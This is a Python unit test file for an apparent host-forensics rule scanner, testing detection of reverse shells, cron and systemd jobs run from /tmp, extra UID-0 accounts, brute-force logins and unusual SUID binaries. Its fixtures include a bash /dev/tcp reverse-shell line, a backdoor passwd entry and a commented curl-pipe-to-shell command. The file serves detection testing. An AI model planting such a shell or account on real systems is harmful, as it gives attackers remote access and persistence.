import json
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from analysis.host_rules import scan_host_files  # noqa: E402


def ids(files):
    return {finding["id"] for finding in scan_host_files(files)}


class HostRuleTests(unittest.TestCase):
    def test_attacks_are_found(self):
        self.assertIn("HOST-BAD-COMMAND", ids({"host/root/.bashrc": b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"}))
        self.assertIn("HOST-TEMP-EXEC", ids({"host/etc/cron.d/x": b"* * * * * root /tmp/a.sh\n"}))
        self.assertIn("HOST-EXTRA-UID0", ids({"host/etc/passwd": b"backdoor:x:0:0::/:/bin/sh\n"}))
        log = b"Failed password for root from 1.2.3.4 port 1\nAccepted password for root from 1.2.3.4 port 1\n"
        self.assertIn("HOST-LOGIN-AFTER-FAILURES", ids({"host/var/log/auth.log": log}))

    def test_normal_files_are_quiet(self):
        clean = {
            "host/etc/passwd": b"root:x:0:0::/root:/bin/bash\n",
            "host/etc/cron.d/job": b"# curl http://x | sh\n0 1 * * * root /usr/bin/curl -s http://localhost/health\n",
            "host/etc/profile": b"export TMPDIR=/tmp/\n",
        }
        self.assertEqual(ids(clean), set())

    def test_suid_rules(self):
        def index(path, mode=0o104755):
            row = {"path": path, "mode": mode, "uid": 0, "size": 1, "mtime": 1, "ctime": 1}
            return {"host/file_index.jsonl": (json.dumps(row) + "\n").encode()}

        def find(path):
            return [f for f in scan_host_files(index(path)) if f["id"] == "HOST-SUID-UNUSUAL"]

        self.assertEqual(find("/usr/local/bin/.helper")[0]["severity"], "HIGH")
        self.assertEqual(find("/tmp/rootsh")[0]["severity"], "HIGH")
        self.assertEqual(find("/opt/google/chrome/chrome-sandbox"), [])
        self.assertEqual(find("/opt/1Password/chrome-sandbox"), [])
        self.assertEqual(find("/opt/vendor/oddtool")[0]["severity"], "MEDIUM")

    def test_systemd_unit_running_from_tmp(self):
        unit = b"[Service]\nExecStart=/tmp/toolkit-lab-payload.sh\n"
        self.assertIn("HOST-TEMP-EXEC", ids({"host/etc/systemd/system/lab.service": unit}))
        self.assertEqual(ids({"host/etc/systemd/system/ok.service": b"[Service]\nExecStart=/usr/bin/sshd -D\n"}), set())

    def test_recent_is_measured_from_collection_time(self):
        row = {"path": "/etc/cron.d/x", "mode": 0o100644, "uid": 0, "size": 1, "mtime": 0, "ctime": 1_000_000}
        def run(collected):
            files = {
                "host/file_index.jsonl": (json.dumps(row) + "\n").encode(),
                "volatile/host_info.json": json.dumps({"collected_at_utc": collected}).encode(),
            }
            return [f["id"] for f in scan_host_files(files)]
        self.assertIn("HOST-RECENT-CHANGE", run("1970-01-13T00:00:00Z"))   # ~1 day later
        self.assertNotIn("HOST-RECENT-CHANGE", run("1970-03-01T00:00:00Z"))  # months later


if __name__ == "__main__":
    unittest.main()
